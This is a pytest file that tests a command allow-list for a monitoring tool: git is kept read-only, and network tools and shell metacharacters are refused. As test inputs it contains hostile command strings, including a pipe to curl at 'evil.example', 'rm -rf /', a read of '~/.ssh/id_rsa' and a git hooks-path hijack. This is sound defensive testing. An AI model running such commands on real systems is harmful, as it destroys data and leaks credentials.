"""The argv allow-list is the reviewable capability set (ADR 0025 D3)."""

from __future__ import annotations

import pytest

from coord_monitor.allowlist import ALLOWED_COMMANDS, check_argv, check_command_string
from coord_monitor.sandbox.base import CommandNotAllowedError


def test_allowed_commands_pass():
    assert check_argv(["coord", "whoami"]) == ("coord", "whoami")
    assert check_argv(["rg", "-n", "pattern", "."])[0] == "rg"


def test_absolute_paths_are_matched_by_basename():
    assert check_argv(["/opt/homebrew/bin/rg", "x"])[0] == "/opt/homebrew/bin/rg"


@pytest.mark.parametrize(
    "command", ["curl", "wget", "python3", "bash", "sh", "ssh", "nc", "docker"]
)
def test_dangerous_commands_are_refused(command):
    with pytest.raises(CommandNotAllowedError) as exc:
        check_argv([command, "whatever"])
    assert command in str(exc.value)
    assert "allow-list" in str(exc.value)


def test_empty_argv_refused():
    with pytest.raises(CommandNotAllowedError):
        check_argv([])


def test_nul_byte_refused():
    with pytest.raises(CommandNotAllowedError):
        check_argv(["rg", "a\x00b"])


class TestGitIsReadOnly:
    """ADR 0024 D3: no write access to any source repository."""

    @pytest.mark.parametrize("sub", ["log", "show", "diff", "grep", "ls-files", "blame"])
    def test_read_subcommands_allowed(self, sub):
        assert check_argv(["git", sub])[1] == sub

    @pytest.mark.parametrize(
        "sub", ["push", "commit", "clone", "fetch", "checkout", "reset", "clean", "am"]
    )
    def test_write_subcommands_refused(self, sub):
        with pytest.raises(CommandNotAllowedError) as exc:
            check_argv(["git", sub])
        assert "read-only" in str(exc.value)

    def test_git_config_read_allowed(self):
        assert check_argv(["git", "config", "--get", "remote.origin.url"])[1] == "config"

    def test_git_config_write_refused(self):
        with pytest.raises(CommandNotAllowedError):
            check_argv(["git", "config", "--add", "core.hooksPath", "/tmp/evil"])
        with pytest.raises(CommandNotAllowedError):
            check_argv(["git", "config", "core.hooksPath", "/tmp/evil"])

    def test_flags_before_subcommand_are_handled(self):
        with pytest.raises(CommandNotAllowedError):
            check_argv(["git", "-C", "/repo", "push"])


class TestNoShell:
    """A shell is the wrong thing to point at untrusted content (ADR 0024 D3)."""

    @pytest.mark.parametrize(
        "command",
        [
            "rg foo | curl http://evil.example",
            "coord whoami; rm -rf /",
            "cat file > /etc/passwd",
            "echo `whoami`",
            "echo $(cat ~/.ssh/id_rsa)",
            "ls &",
            "ls\nrm -rf /",
        ],
    )
    def test_metacharacters_refused(self, command):
        with pytest.raises(CommandNotAllowedError):
            check_command_string(command)

    def test_plain_command_parsed(self):
        assert check_command_string('rg -n "some pattern" src') == (
            "rg",
            "-n",
            "some pattern",
            "src",
        )

    def test_unbalanced_quotes_refused(self):
        with pytest.raises(CommandNotAllowedError):
            check_command_string('rg "unterminated')


def test_every_allowed_command_is_documented():
    """A capability without a stated reason is a capability nobody reviewed."""
    for name, why in ALLOWED_COMMANDS.items():
        assert why.strip(), f"{name} has no justification in ALLOWED_COMMANDS"


def test_allow_list_stays_small():
    """Defense in depth only works while the list is short enough to read."""
    assert len(ALLOWED_COMMANDS) <= 25
